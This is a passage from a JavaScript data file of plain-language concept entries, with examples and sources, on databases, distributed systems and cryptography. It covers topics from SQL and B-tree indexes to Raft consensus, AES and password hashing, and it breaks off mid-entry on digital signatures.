/* data/computing/concepts-3.js — collection: concepts (databases, distributed systems, security) */
window.SITE.concepts.push(
{
  id: 'relational-databases-and-sql',
  checked: '2026-12',
  title: 'Relational databases and SQL',
  category: 'databases',
  summary: 'A relational database stores data in tables of rows and columns, links tables through keys, and lets you ask questions in SQL — describing what you want, not how to fetch it.',
  body: [
    'Think of a well-kept set of registers in a school office: one register of students, one of classes, one of fees paid. Each row has a unique number, and the fees register refers to a student by that number instead of copying their whole address. A **relational database** is this idea made rigorous, proposed by Edgar F. Codd at IBM in 1970.',
    'Data lives in **tables** (relations). Each **row** is one record and each **column** a typed attribute. A **primary key** uniquely identifies each row (e.g. `student_id`). A **foreign key** in another table points to it, so `fees.student_id` must match a real student. Splitting data so each fact is stored once is called **normalisation**; it avoids contradictions such as a student having two different phone numbers in two places.',
    '**SQL** (Structured Query Language, developed at IBM in the 1970s and standardised by ANSI/ISO from 1986) is the language for working with relational data. It is **declarative**: `SELECT name FROM students WHERE city = \'Mysuru\' ORDER BY name;` says *what* you want, and the database’s **query planner** decides *how* — which indexes to use, in what order to **JOIN** tables. Other core statements are `INSERT`, `UPDATE`, `DELETE` and `CREATE TABLE`; `GROUP BY` with functions like `COUNT` and `SUM` produces summaries.',
    'Popular relational databases include **PostgreSQL**, **MySQL/MariaDB**, **SQLite** (inside almost every phone and browser), **Oracle Database** and **Microsoft SQL Server**; cloud versions include Amazon Aurora and Google Cloud SQL. They offer **transactions** with ACID guarantees, **constraints** that reject bad data, and decades of tooling.',
    'Why it matters: most business data — bank accounts, orders, railway reservations, payroll — sits in relational databases. SQL is one of the most valuable and long-lived skills in computing; the same basic queries written in the 1990s still run today.'
  ],
  example: 'To find each customer’s total spend: `SELECT c.name, SUM(o.amount) AS total FROM customers c JOIN orders o ON o.customer_id = c.id GROUP BY c.name ORDER BY total DESC;` The database matches orders to customers by the foreign key and adds up the amounts.',
  tags: ['databases', 'sql', 'beginner'],
  related: ['indexes-and-b-trees', 'transactions-and-acid', 'nosql-families', 'sql-injection-and-xss'],
  sources: [
    { t: 'Relational database — Wikipedia', u: 'https://en.wikipedia.org/wiki/Relational_database', k: 'wiki', unverified: true },
    { t: 'SQL — Wikipedia', u: 'https://en.wikipedia.org/wiki/SQL', k: 'wiki' },
    { t: 'PostgreSQL documentation', u: 'https://www.postgresql.org/docs/', k: 'docs', unverified: true }
  ]
},
{
  id: 'indexes-and-b-trees',
  checked: '2026-12',
  title: 'Database indexes and B-trees',
  category: 'databases',
  summary: 'An index is a sorted lookup structure that lets a database find rows without scanning the whole table. Most databases use B-trees: wide, shallow trees that reach any key in a handful of disk reads.',
  body: [
    'Finding every mention of “Ashoka” in a 1,000-page history book by reading every page is slow. The index at the back lists terms alphabetically with page numbers, so you jump straight there. A **database index** does the same: a separate, sorted structure mapping column values to the rows that contain them.',
    'Without an index, a query like `WHERE phone = \'9876543210\'` forces a **full table scan** — reading every row, O(n). With an index on `phone`, the database finds the entry in about O(log n) steps. Indexes also speed up sorting (`ORDER BY`), range queries (`WHERE amount BETWEEN 100 AND 500`) and joins.',
    'The standard structure is the **B-tree** (invented by Rudolf Bayer and Edward McCreight in 1970–72) and its variant the **B+ tree**. Each **node** fills a whole disk page and holds many sorted keys — often hundreds — with pointers to children between them. Because each node branches so widely, the tree is very **shallow**: three or four levels can index hundreds of millions of rows. In a B+ tree, all data pointers live in the **leaves**, which are linked in order so range scans just walk along them. When a node fills up, it **splits** in two and pushes a key up to its parent, keeping the tree balanced.',
    'Indexes are not free. Each one takes storage and must be updated on every `INSERT`, `UPDATE` or `DELETE`, slowing writes. An index on a low-variety column (like gender) rarely helps. **Composite indexes** on several columns only help queries that use their leading column(s). Other index types include **hash indexes** (fast equality only), **full-text** indexes and **LSM-trees**, which many NoSQL stores use to make writes cheaper.',
    'Why it matters: a missing index is the single most common cause of slow database queries; adding the right one can turn a 30-second query into a 3-millisecond one. Tools like `EXPLAIN` show whether a query uses an index or scans the table.'
  ],
  formula: 'Depth of a B-tree ≈ log_b(n), where b = keys per node  ·  e.g. b = 500, n = 10⁸ → depth ≈ 3',
  example: 'A table of 1 crore (10 million) UPI transactions. Searching by `txn_id` without an index reads all 1 crore rows. With a B-tree index holding about 500 keys per node, the database touches about 3 nodes and then the one matching row.',
  viz: 'btree-index',
  tags: ['databases', 'indexes', 'performance'],
  related: ['relational-databases-and-sql', 'big-o-notation', 'hashing-and-hash-tables', 'file-systems'],
  sources: [
    { t: 'B-tree — Wikipedia', u: 'https://en.wikipedia.org/wiki/B-tree', k: 'wiki' },
    { t: 'Database index — Wikipedia', u: 'https://en.wikipedia.org/wiki/Database_index', k: 'wiki', unverified: true },
    { t: 'Use The Index, Luke — SQL indexing explained', u: 'https://use-the-index-luke.com/', k: 'reference', unverified: true }
  ]
},
{
  id: 'transactions-and-acid',
  confidence: 'medium', checked: '2026-12',
  title: 'Transactions and ACID',
  category: 'databases',
  summary: 'A transaction groups several database changes into one all-or-nothing unit. ACID — atomicity, consistency, isolation, durability — is the set of guarantees that keeps money and records correct even with crashes and many users at once.',
  body: [
    'Transferring ₹5,000 from Asha’s account to Ravi’s is two steps: subtract from Asha, add to Ravi. If the power fails between them, money vanishes. A **transaction** wraps both steps so they either both happen or neither does.',
    'In SQL you write `BEGIN; UPDATE accounts SET balance = balance - 5000 WHERE id = \'asha\'; UPDATE accounts SET balance = balance + 5000 WHERE id = \'ravi\'; COMMIT;`. If anything goes wrong before `COMMIT`, you (or the database) issue `ROLLBACK` and every change in the transaction is undone.',
    'The guarantees are summed up as **ACID**: **Atomicity** — all or nothing. **Consistency** — the transaction moves the database from one valid state to another, respecting rules such as “balance may not go negative” and foreign keys. **Isolation** — concurrent transactions do not see each other’s half-finished work; the result is as if they ran in some order (depending on the isolation level). **Durability** — once the database says “committed”, the change survives crashes and power cuts.',
    'Databases achieve durability and atomicity with a **write-ahead log (WAL)**: changes are first appended to a log on disk and only later applied to the main data files, so after a crash the database can replay committed work and discard incomplete work. Isolation is provided by **locks** or by **multi-version concurrency control (MVCC)**, where readers see a consistent snapshot while writers create new row versions.',
    'Why it matters: ACID transactions are why you can trust bank balances, railway seat bookings and inventory counts. Many NoSQL and distributed databases relaxed these guarantees for scale and speed; several have since added transactions back because application developers found life without them error-prone.'
  ],
  example: 'Two people try to book the last tatkal seat at the same instant. Inside a transaction, each checks `seats_left > 0` and decrements it. With proper isolation (e.g. a row lock via `SELECT … FOR UPDATE`), one succeeds and the other sees 0 seats and fails cleanly — no double booking.',
  tags: ['databases', 'transactions', 'acid'],
  related: ['isolation-levels', 'relational-databases-and-sql', 'concurrency-and-locks', 'sharding-and-replication'],
  sources: [
    { t: 'ACID — Wikipedia', u: 'https://en.wikipedia.org/wiki/ACID', k: 'wiki', unverified: true },
    { t: 'Database transaction — Wikipedia', u: 'https://en.wikipedia.org/wiki/Database_transaction', k: 'wiki', unverified: true }
  ]
},
{
  id: 'isolation-levels',
  checked: '2026-12',
  title: 'Transaction isolation levels',
  category: 'databases',
  summary: 'Perfect isolation is expensive, so databases offer levels — read uncommitted, read committed, repeatable read, serializable — that allow different anomalies in exchange for speed. Knowing which one you are using prevents subtle bugs.',
  body: [
    'Imagine several clerks updating the same set of ledgers. Full isolation is like letting only one clerk touch the books at a time — safe but slow. Weaker isolation lets them work in parallel, but sometimes one clerk reads a half-written entry or a number that changes under their feet. **Isolation levels** choose where on that spectrum a database sits.',
    'The SQL standard defines four levels by which **anomalies** they prevent. A **dirty read** is seeing another transaction’s uncommitted change. A **non-repeatable read** is reading the same row twice and getting different values because someone committed in between. A **phantom** is re-running a query and finding new rows that match. **Read uncommitted** allows all three; **read committed** stops dirty reads; **repeatable read** also stops non-repeatable reads; **serializable** stops all, making the result equivalent to running transactions one after another.',
    'Real databases differ in details. PostgreSQL defaults to **read committed**; MySQL’s InnoDB engine defaults to **repeatable read**. Many systems implement **snapshot isolation** using MVCC: each transaction sees the database as of its start. Snapshot isolation avoids the classic anomalies but still permits **write skew** — two transactions each read overlapping data, make decisions, and write different rows, together breaking a rule neither broke alone.',
    'Another common bug at weaker levels is the **lost update**: two transactions read a counter, both add one and write back, and one increment disappears. Remedies include atomic updates (`SET stock = stock - 1`), explicit row locks (`SELECT … FOR UPDATE`), optimistic checks with a version column, or simply using serializable isolation and retrying when the database reports a conflict.',
    'Why it matters: most applications run at the default level without realising it, and concurrency bugs show up only under load — oversold stock, double-spent coupons, duty rosters with nobody on call. Choosing the level deliberately, and testing with concurrent requests, is part of building correct systems.'
  ],
  example: 'A hospital rule says at least one doctor must be on call. Two doctors on call each open a transaction, see “2 on call”, and each sets themselves off call. Under snapshot isolation both commit and nobody is on call (write skew). Under serializable isolation, one of the two transactions is aborted and must retry.',
  tags: ['databases', 'transactions', 'concurrency'],
  related: ['transactions-and-acid', 'concurrency-and-locks', 'cap-theorem'],
  sources: [
    { t: 'Isolation (database systems) — Wikipedia', u: 'https://en.wikipedia.org/wiki/Isolation_(database_systems)', k: 'wiki', unverified: true },
    { t: 'PostgreSQL documentation: Transaction Isolation', u: 'https://www.postgresql.org/docs/current/transaction-iso.html', k: 'docs' }
  ]
},
{
  id: 'nosql-families',
  confidence: 'medium', checked: '2026-12',
  title: 'NoSQL databases: key-value, document, wide-column and graph',
  category: 'databases',
  summary: 'NoSQL is an umbrella for databases that do not use the classic relational table model. The main families — key-value, document, wide-column and graph — each trade some relational features for flexibility, scale or a better fit to particular data.',
  body: [
    'A relational database is like a strict accountant’s ledger: every page has the same columns. Sometimes you need a filing cabinet of folders with different papers in each (documents), a giant locker room where you only ever ask for locker number X (key-value), or a map of who knows whom (graph). **NoSQL** databases offer these other shapes.',
    'The term took off around 2009 as web companies needed to store huge, fast-changing data across many cheap servers. Influential designs included Google’s **Bigtable** (2006 paper) and Amazon’s **Dynamo** (2007 paper). Many NoSQL systems were built to **scale out** horizontally and stay available during failures, often accepting **eventual consistency**.',
    'The main families: **Key-value stores** (Redis, Amazon DynamoDB, etcd) — look up a value by its key, extremely fast; great for caches, sessions, counters. **Document stores** (MongoDB, Couchbase, Firestore) — store JSON-like documents with nested fields and flexible schemas; natural for product catalogues or user profiles. **Wide-column stores** (Apache Cassandra, HBase, ScyllaDB) — rows with many dynamic columns, partitioned across nodes, tuned for very high write rates such as logs and time series. **Graph databases** (Neo4j, Amazon Neptune) — nodes and relationships as first-class data, ideal for social networks, recommendations and fraud rings.',
    'Trade-offs: many NoSQL stores offer limited joins and weaker transactions, so you design data around the queries you will run (“query-first modelling”) and often duplicate data. The lines have blurred: relational databases like PostgreSQL store JSON well, and several NoSQL systems now support transactions and SQL-like query languages. “NoSQL” is often read as “not only SQL”.',
    'Why it matters: picking a database is picking trade-offs. Most applications are well served by a relational database plus a cache; NoSQL shines for specific access patterns, scale or data shapes. Large systems often use several kinds together (“polyglot persistence”).'
  ],
  example: 'A food-delivery app might keep orders and payments in PostgreSQL (needs transactions), the live location of riders in Redis (fast key-value updates every few seconds), the restaurant menu in a document store, and delivery event logs in Cassandra.',
  tags: ['databases', 'nosql'],
  related: ['relational-databases-and-sql', 'sharding-and-replication', 'cap-theorem', 'consistent-hashing', 'caching-and-lru'],
  sources: [
    { t: 'NoSQL — Wikipedia', u: 'https://en.wikipedia.org/wiki/NoSQL', k: 'wiki', unverified: true },
    { t: 'Dynamo: Amazon’s Highly Available Key-value Store (2007 paper)', u: 'https://www.allthingsdistributed.com/files/amazon-dynamo-sosp2007.pdf', k: 'paper', unverified: true }
  ]
},
{
  id: 'consistent-hashing',
  checked: '2026-12',
  title: 'Consistent hashing',
  category: 'distributed',
  summary: 'Consistent hashing places servers and keys on a circle so that adding or removing a server moves only a small share of keys, instead of reshuffling almost everything as simple “hash mod N” does.',
  body: [
    'Suppose you split customer files among 4 clerks by “customer number mod 4”. Hire a fifth clerk and switch to “mod 5”, and almost every file changes hands — a disaster if the files are in caches or on different machines. **Consistent hashing**, described by David Karger and colleagues in 1997, avoids this.',
    'Picture a **ring** of hash values (say 0 to 2³²−1, wrapped into a circle). Each **server** is hashed to a point on the ring. Each **key** is also hashed to a point, and belongs to the first server found by walking **clockwise** from it. To add a server, place it on the ring: it takes over only the keys between it and its predecessor. Removing a server hands its keys to the next one clockwise. On average only about **1/N** of keys move when the number of servers changes.',
    'With few servers, random placement can be lumpy — one server might own a much larger arc than another. The fix is **virtual nodes**: each physical server is placed at many points (e.g. dozens or hundreds) on the ring, which evens out the load and lets bigger machines take more points. Variants such as **rendezvous (highest-random-weight) hashing** and **jump consistent hashing** solve the same problem differently.',
    'Consistent hashing is used in distributed caches (Memcached client libraries), **Amazon Dynamo** and its descendants (DynamoDB, Cassandra, Riak) to partition data, in CDNs and load balancers to keep a user or object on the same server, and in sharded message systems.',
    'Why it matters: in large systems servers are added and fail all the time. Moving only a small fraction of data on each change keeps caches warm and avoids huge data migrations — a key building block in system-design interviews and real infrastructure alike.'
  ],
  formula: 'Expected fraction of keys that move when going from N to N+1 servers ≈ 1 ÷ (N+1)  (vs ≈ N ÷ (N+1) with hash mod N)',
  example: 'A cache cluster has 4 servers holding 1 million keys. Adding a fifth with “hash mod N” remaps about 80% of keys, so the cache is suddenly mostly empty and the database is flooded. With consistent hashing, only about 20% move — the new server’s share.',
  viz: 'consistent-hashing',
  tags: ['distributed', 'hashing', 'system-design'],
  related: ['hashing-and-hash-tables', 'sharding-and-replication', 'load-balancing', 'nosql-families'],
  sources: [
    { t: 'Consistent hashing — Wikipedia', u: 'https://en.wikipedia.org/wiki/Consistent_hashing', k: 'wiki', unverified: true },
    { t: 'Rendezvous hashing — Wikipedia', u: 'https://en.wikipedia.org/wiki/Rendezvous_hashing', k: 'wiki', unverified: true },
    { t: 'Consistent Hashing and Random Trees (STOC 1997)', u: 'https://courses.e-ce.uth.gr/CE623/STOC_1997_Consistent_hashing.pdf', k: 'paper' }
  ]
},
{
  id: 'sharding-and-replication',
  confidence: 'medium', checked: '2026-12',
  title: 'Sharding and replication',
  category: 'distributed',
  summary: 'Replication keeps copies of the same data on several machines for safety and read speed; sharding splits data into parts stored on different machines so the total can exceed what one server can handle. Big systems use both.',
  body: [
    'A national library keeps **copies** of popular books in several branches so a fire in one does not lose them and more readers can borrow at once — that is **replication**. It also splits its collection by subject among buildings because no single building can hold everything — that is **sharding** (also called **partitioning**).',
    '**Replication**: the common setup is **leader–follower** (primary–replica). All writes go to the leader, which streams changes to followers; reads can be spread across followers. If the leader fails, a follower is **promoted**. Replication can be **synchronous** (the leader waits for followers to confirm — safer, slower) or **asynchronous** (faster, but a failover may lose the latest writes, and followers may serve slightly stale data — **replication lag**). **Multi-leader** and **leaderless** (quorum-based, as in Dynamo-style stores) designs allow writes in several places at the cost of resolving conflicts.',
    '**Sharding**: each shard holds a subset of rows, chosen by a **shard key**. *Range sharding* (customers A–F on shard 1, G–M on shard 2) keeps ranges together but can create hot spots; *hash sharding* spreads load evenly but makes range queries touch every shard. A routing layer or the client library sends each query to the right shard; **consistent hashing** keeps rebalancing cheap.',
    'Sharding adds complexity: queries and transactions that span shards are slow or limited, a poorly chosen shard key creates **hot shards** (e.g. one celebrity’s account), and resharding a live system is hard. Teams usually exhaust simpler options — bigger machines, read replicas, caching — before sharding.',
    'Why it matters: these two techniques are how systems like WhatsApp, Instagram, UPI switches and large e-commerce sites store billions of records with high availability. In practice each shard is itself replicated, so losing one machine loses neither data nor service.'
  ],
  example: 'A ride-hailing app shards trips by `city_id`: Bengaluru trips on shard 3, Mumbai on shard 7. Each shard has one leader and two followers in different availability zones. Analytics queries read from followers; if shard 3’s leader dies, a follower takes over within seconds.',
  tags: ['distributed', 'databases', 'scalability'],
  related: ['consistent-hashing', 'cap-theorem', 'consensus-raft-and-paxos', 'nosql-families', 'transactions-and-acid'],
  sources: [
    { t: 'Shard (database architecture) — Wikipedia', u: 'https://en.wikipedia.org/wiki/Shard_(database_architecture)', k: 'wiki', unverified: true },
    { t: 'Replication (computing) — Wikipedia', u: 'https://en.wikipedia.org/wiki/Replication_(computing)', k: 'wiki', unverified: true }
  ]
},
{
  id: 'cap-theorem',
  checked: '2026-12',
  title: 'The CAP theorem',
  category: 'distributed',
  summary: 'When a network partition cuts replicas off from each other, a distributed data store must choose: refuse some requests to stay consistent, or keep answering and risk returning stale or conflicting data.',
  body: [
    'Two branch offices share a customer register and keep their copies in sync by phone. One day the phone line goes dead. A customer walks into branch A and updates their address. Branch A can either refuse the update until the line is back (staying **consistent** but not **available**), or accept it — and then branch B, still answering questions, gives the old address (available but not consistent). There is no third option while the line is down.',
    'That is the **CAP theorem**, proposed as a conjecture by Eric Brewer in 2000 and proved by Seth Gilbert and Nancy Lynch in 2002. Its three properties: **Consistency** (every read sees the most recent write — strictly, *linearizability*), **Availability** (every request to a working node gets a non-error response), and **Partition tolerance** (the system keeps operating despite messages being lost between nodes).',
    'The popular slogan “pick two of three” is misleading. Networks *do* partition, so partition tolerance is not optional; the real choice is what to do **during** a partition: **CP** systems (e.g. those built on consensus, such as etcd, ZooKeeper, or Spanner-style databases) refuse or delay some requests; **AP** systems (e.g. Cassandra and DynamoDB in their default modes) keep serving and reconcile later. When the network is healthy, a system can offer both.',
    'A useful extension is **PACELC** (Daniel Abadi): if there is a **P**artition, choose **A** or **C**; **E**lse, choose between **L**atency and **C**onsistency — because even without failures, waiting for replicas to agree makes requests slower. Many databases let you tune this per request with quorum settings.',
    'Why it matters: CAP frames real product decisions. A bank balance or seat booking usually needs consistency (better to show an error than double-spend). A social-media like count or shopping-cart view can tolerate brief staleness for higher availability.'
  ],
  example: 'A three-replica store is split: replica 1 on one side, replicas 2 and 3 on the other. A CP system lets only the majority side (2 and 3) accept writes; replica 1 returns errors. An AP system lets both sides accept writes, and when the partition heals it must merge them — for example, “last write wins” or keeping both versions for the app to resolve.',
  viz: 'cap-theorem',
  tags: ['distributed', 'consistency', 'theory'],
  related: ['consensus-raft-and-paxos', 'sharding-and-replication', 'nosql-families', 'isolation-levels'],
  sources: [
    { t: 'CAP theorem — Wikipedia', u: 'https://en.wikipedia.org/wiki/CAP_theorem', k: 'wiki' },
    { t: 'PACELC theorem — Wikipedia', u: 'https://en.wikipedia.org/wiki/PACELC_theorem', k: 'wiki' }
  ]
},
{
  id: 'consensus-raft-and-paxos',
  confidence: 'medium', checked: '2026-12',
  title: 'Consensus: Raft and Paxos',
  category: 'distributed',
  summary: 'Consensus algorithms let a group of machines agree on a single sequence of decisions even when some crash or messages are lost. Paxos is the classic; Raft was designed to be easier to understand and is now widely used.',
  body: [
    'A committee must keep one official minutes book, but members sometimes fall ill or miss messages. The rule: elect a chair; the chair proposes each entry; it becomes official once a **majority** has recorded it. If the chair disappears, the others hold a new election. As long as most members are present, the minutes stay consistent. That is the heart of **consensus**.',
    'Why it is hard: machines fail, networks delay or drop messages, and there is no perfectly reliable clock to tell a slow machine from a dead one. Yet systems need a single agreed answer — who is the leader, which config is current, what order writes happened in. Consensus provides a **replicated log**: every node applies the same commands in the same order, giving a **replicated state machine**.',
    '**Paxos**, devised by Leslie Lamport (with a plainer “Paxos Made Simple” paper later), was the classic solution and underlies systems like Google’s Chubby lock service. It is famously difficult to understand and implement fully. **Raft**, published by Diego Ongaro and John Ousterhout in 2014, splits the problem into **leader election**, **log replication** and **safety**, aiming for clarity.',
    'In Raft, each node is a **follower**, **candidate** or **leader**. Time is divided into numbered **terms**. If a follower hears nothing from a leader within a randomised **election timeout**, it becomes a candidate, increments the term and asks for votes; whoever gets votes from a **majority** becomes leader. The leader appends client commands to its log and replicates them; an entry is **committed** once a majority stores it. A cluster of 2f+1 nodes tolerates f failures — 3 nodes survive 1 failure, 5 survive 2.',
    'Why it matters: Raft and Paxos sit underneath etcd (the brain of Kubernetes), Consul, ZooKeeper (which uses a similar protocol, ZAB), CockroachDB, TiDB and many cloud control planes. Whenever a system must never have “two leaders” or lose a committed write, consensus is usually involved.'
  ],
  formula: 'Majority (quorum) of n nodes = ⌊n/2⌋ + 1  ·  failures tolerated = ⌊(n − 1)/2⌋',
  example: 'A 5-node etcd cluster has a leader in term 7. The leader’s machine loses power. After about 150–300 ms without heartbeats, node C times out first, starts term 8 and receives votes from itself, A and D — a majority of 3 — and becomes leader. Writes resume; the cluster would survive one more failure.',
  viz: 'raft-election',
  tags: ['distributed', 'consensus', 'raft'],
  related: ['cap-theorem', 'sharding-and-replication', 'containers-and-kubernetes'],
  sources: [
    { t: 'The Raft Consensus Algorithm (official site)', u: 'https://raft.github.io/', k: 'official' },
    { t: 'Raft (algorithm) — Wikipedia', u: 'https://en.wikipedia.org/wiki/Raft_(algorithm)', k: 'wiki' },
    { t: 'Paxos (computer science) — Wikipedia', u: 'https://en.wikipedia.org/wiki/Paxos_(computer_science)', k: 'wiki', unverified: true }
  ]
},
{
  id: 'symmetric-encryption',
  checked: '2026-12',
  title: 'Symmetric encryption (AES)',
  category: 'security',
  summary: 'Symmetric encryption uses the same secret key to lock and unlock data. It is very fast and protects almost all data at rest and in transit; the hard part is sharing the key safely, which is where public-key cryptography comes in.',
  body: [
    'A locked steel trunk with two identical keys: whoever has a key can lock or open it. **Symmetric encryption** works the same way — one shared **secret key** turns readable **plaintext** into scrambled **ciphertext** and back again.',
    'The standard algorithm today is **AES** (Advanced Encryption Standard), selected by the US standards body NIST in 2000 (and published as the standard FIPS 197 in 2001) after an open international competition; the winning design, *Rijndael*, came from two Belgian cryptographers. AES is a **block cipher** working on 128-bit blocks with keys of 128, 192 or 256 bits. Modern CPUs have special instructions that make it extremely fast. **ChaCha20** is a popular alternative, especially on phones without AES hardware.',
    'A block cipher alone is not enough; it is used in a **mode of operation**. Modern systems use **authenticated encryption** such as **AES-GCM** or **ChaCha20-Poly1305**, which both hide the data and detect any tampering. Older modes like ECB leak patterns (the famous “ECB penguin” image still shows the penguin’s outline after encryption) and should not be used. Each encryption also needs a unique **nonce** (number used once); reusing it with the same key can be catastrophic.',
    'Security rests entirely on the key. A 128-bit key has about 3.4 × 10³⁸ possibilities, far beyond any brute-force search. The real risks are weak keys derived from guessable passwords, keys stored next to the data they protect, and **key distribution** — how do two parties who have never met agree on a key? Public-key cryptography and key exchange (as in TLS) solve that, then hand over to fast symmetric encryption for the bulk data.',
    'Why it matters: symmetric encryption protects your phone’s storage, Wi-Fi traffic (WPA2/WPA3), HTTPS sessions, VPNs, WhatsApp messages and cloud disks. Good practice is to use well-reviewed libraries and never invent your own cipher.'
  ],
  example: 'BitLocker on Windows, FileVault on macOS and Android’s file-based encryption use AES to encrypt the disk. The AES key itself is protected by your PIN or password plus a hardware chip (TPM or secure enclave), so a stolen laptop’s disk is unreadable without them.',
  tags: ['security', 'encryption', 'aes'],
  related: ['public-key-cryptography', 'tls', 'encryption-at-rest-and-in-transit', 'cryptographic-hashing-and-passwords'],
  sources: [
    { t: 'Advanced Encryption Standard — Wikipedia', u: 'https://en.wikipedia.org/wiki/Advanced_Encryption_Standard', k: 'wiki' },
    { t: 'Symmetric-key algorithm — Wikipedia', u: 'https://en.wikipedia.org/wiki/Symmetric-key_algorithm', k: 'wiki', unverified: true },
    { t: 'NIST: new standard for global information security (AES, 2001)', u: 'https://www.nist.gov/news-events/news/2001/12/commerce-secretary-announces-new-standard-global-information-security', k: 'gov' }
  ]
},
{
  id: 'public-key-cryptography',
  confidence: 'medium', checked: '2026-12',
  title: 'Public-key cryptography',
  category: 'security',
  summary: 'Public-key cryptography gives each party a key pair: a public key anyone may use to encrypt to them or verify their signatures, and a private key only they hold. It lets strangers communicate securely without first sharing a secret.',
  body: [
    'Imagine handing out open padlocks to anyone who asks, while keeping the only key in your pocket. Anyone can put a message in a box and snap your padlock shut, but only you can open it. Your padlock is the **public key**; your pocket key is the **private key**. This is **public-key** (or **asymmetric**) cryptography.',
    'The idea was published by Whitfield Diffie and Martin Hellman in 1976 (with Ralph Merkle’s related work), solving the ancient problem of agreeing on a secret over a public channel. In 1977 Ron Rivest, Adi Shamir and Leonard Adleman published **RSA**, the first widely used system for both encryption and signatures. (Researchers at the UK’s GCHQ had found similar ideas earlier, but it stayed classified until 1997.)',
    'RSA’s security rests on the difficulty of **factoring**: multiplying two large primes is easy, but recovering them from their product (2,048 bits or more) is infeasible with known methods. **Elliptic-curve cryptography (ECC)** offers the same security with much smaller keys — a 256-bit EC key is roughly comparable to a 3,072-bit RSA key — so it is now preferred in TLS and phones. **Diffie–Hellman key exchange** lets two parties derive a shared secret without ever sending it.',
    'Two directions of use: **encryption** (encrypt with the recipient’s public key; only their private key decrypts) and **digital signatures** (sign with your private key; anyone verifies with your public key). Public-key operations are slow, so real systems use them only to exchange or protect a symmetric key, then switch to fast symmetric encryption like AES. The big practical question is trusting that a public key really belongs to who it claims — solved by **certificates**.',
    'Why it matters: public-key cryptography secures HTTPS, SSH logins, software updates, Aadhaar e-sign and digital signature certificates, cryptocurrencies and end-to-end encrypted messaging. A large enough **quantum computer** could break RSA and ECC, so new **post-quantum** algorithms (standardised by NIST in 2024) are being rolled out.'
  ],
  formula: 'RSA (toy): pick primes p, q; n = p × q; choose e; find d with e × d ≡ 1 mod (p−1)(q−1). Encrypt c = mᵉ mod n; decrypt m = cᵈ mod n.',
  example: 'Toy RSA with p = 3, q = 11: n = 33, (p−1)(q−1) = 20, choose e = 3, then d = 7 (since 3 × 7 = 21 ≡ 1 mod 20). Encrypt m = 4: 4³ = 64 mod 33 = 31. Decrypt: 31⁷ mod 33 = 4. Real keys use primes hundreds of digits long.',
  viz: 'public-key-crypto',
  tags: ['security', 'cryptography', 'rsa'],
  related: ['symmetric-encryption', 'digital-signatures-and-certificates', 'tls', 'cryptographic-hashing-and-passwords'],
  sources: [
    { t: 'Public-key cryptography — Wikipedia', u: 'https://en.wikipedia.org/wiki/Public-key_cryptography', k: 'wiki', unverified: true },
    { t: 'RSA (cryptosystem) — Wikipedia', u: 'https://en.wikipedia.org/wiki/RSA_(cryptosystem)', k: 'wiki', unverified: true },
    { t: 'NIST Post-Quantum Cryptography project', u: 'https://csrc.nist.gov/projects/post-quantum-cryptography', k: 'gov' },
    { t: 'NIST releases first 3 finalized post-quantum encryption standards (2024)', u: 'https://www.nist.gov/news-events/news/2024/08/nist-releases-first-3-finalized-post-quantum-encryption-standards', k: 'gov' }
  ]
},
{
  id: 'cryptographic-hashing-and-passwords',
  checked: '2026-12',
  title: 'Cryptographic hashes and storing passwords',
  category: 'security',
  summary: 'A cryptographic hash turns any data into a fixed-size fingerprint that cannot be reversed or forged. Websites should store passwords only as slow, salted hashes (bcrypt, scrypt, Argon2) so a stolen database does not reveal them.',
  body: [
    'A fingerprint identifies a person without containing the person. A **cryptographic hash function** produces a fingerprint (a **digest**) of any data — a file, a message, a password — of fixed length, such as 256 bits for **SHA-256**. Change one letter of the input and the digest changes completely.',
    'Required properties: **pre-image resistance** (given a digest, you cannot find an input that produces it), **second pre-image resistance** (given one input, you cannot find another with the same digest) and **collision resistance** (you cannot find any two inputs with the same digest). **MD5** and **SHA-1** are broken for collisions and should not be used for security; **SHA-256**, **SHA-3** and **BLAKE2/3** are current choices. Hashes verify downloads, power digital signatures, identify Git commits and link blocks in blockchains.',
    '**Password storage** is a special case. A site must never store your password in plain text, nor merely encrypted (the key could leak). It stores a hash and, at login, hashes what you type and compares. But fast hashes like SHA-256 let attackers test billions of guesses per second on stolen hashes, and precomputed tables (**rainbow tables**) crack common passwords instantly.',
    'The defences: a unique random **salt** per user, stored alongside the hash, so identical passwords produce different hashes and precomputed tables are useless; and a deliberately **slow, memory-hard** password-hashing function — **Argon2** (winner of the 2015 Password Hashing Competition), **scrypt**, **bcrypt** or **PBKDF2** with many iterations — so each guess costs real time and memory. Some systems add a secret **pepper** kept outside the database.',
    'Why it matters: data breaches are routine; whether your password leaks depends on how the site stored it. For users, the lesson is to use a password manager with unique passwords per site and turn on **multi-factor authentication**. For developers: never roll your own scheme — use your framework’s password-hashing library.'
  ],
  formula: 'stored = Argon2id(password, salt, memory, iterations)  ·  digest = SHA-256(data) → 256 bits (64 hex characters)',
  example: 'SHA-256 of “hello” begins `2cf24dba…`, while “Hello” gives a totally different digest beginning `185f8db3…`. If two users both choose “Bengaluru@123”, salting gives them different stored hashes, so cracking one does not reveal the other.',
  tags: ['security', 'hashing', 'passwords'],
  related: ['hashing-and-hash-tables', 'digital-signatures-and-certificates', 'authentication-vs-authorisation', 'symmetric-encryption'],
  sources: [
    { t: 'Cryptographic hash function — Wikipedia', u: 'https://en.wikipedia.org/wiki/Cryptographic_hash_function', k: 'wiki', unverified: true },
    { t: 'OWASP Password Storage Cheat Sheet', u: 'https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html', k: 'reference' }
  ]
},
{
  id: 'digital-signatures-and-certificates',
  confidence: 'medium', checked: '2026-12',
  title: 'Digital signatures and certificates',
  category: 'security',
  summary: 'A digital signature proves who created a message and that it was not altered. A certificate is a signed statement from a trusted authority binding a public key to a name, which is how your browser knows it is really talking to your bank.',
  body: [
    'A wax seal on a royal letter proved who sent it and that it had not been opened. A **digital signature** is a mathematical seal: the sender signs with their **private key**, and anyone with their **public key** can check that the signature is valid for exactly that message.',
    'In practice the sender hashes the message (e.g. with SHA-256) and signs the hash using an algorithm such as **RSA**, **ECDSA** or **Ed25519**. The verifier recomputes the hash and checks the signature with the public key. If even one bit of the message changed, verification fails. Signatures provide **authenticity**, **integrity** and **non-repudiation** (the signer cannot easily deny signing). They protect software updates, app-store packages, email (DKIM), Git commits, PDFs and legal documents.',
    'Signatures only help if you know whose public key you are holding. A **certificate** (in the **X.509** format) packages a public key with an identity — like `www.examplebank.in` — and validity dates, all signed by a **certificate authority (CA)**. Your browser and operating system ship with a list of trusted **root CAs**. A site’s certificate is usually signed by an **intermediate CA**, which is signed by a root, forming a **chain of trust** that the browser verifies during the TLS handshake.',
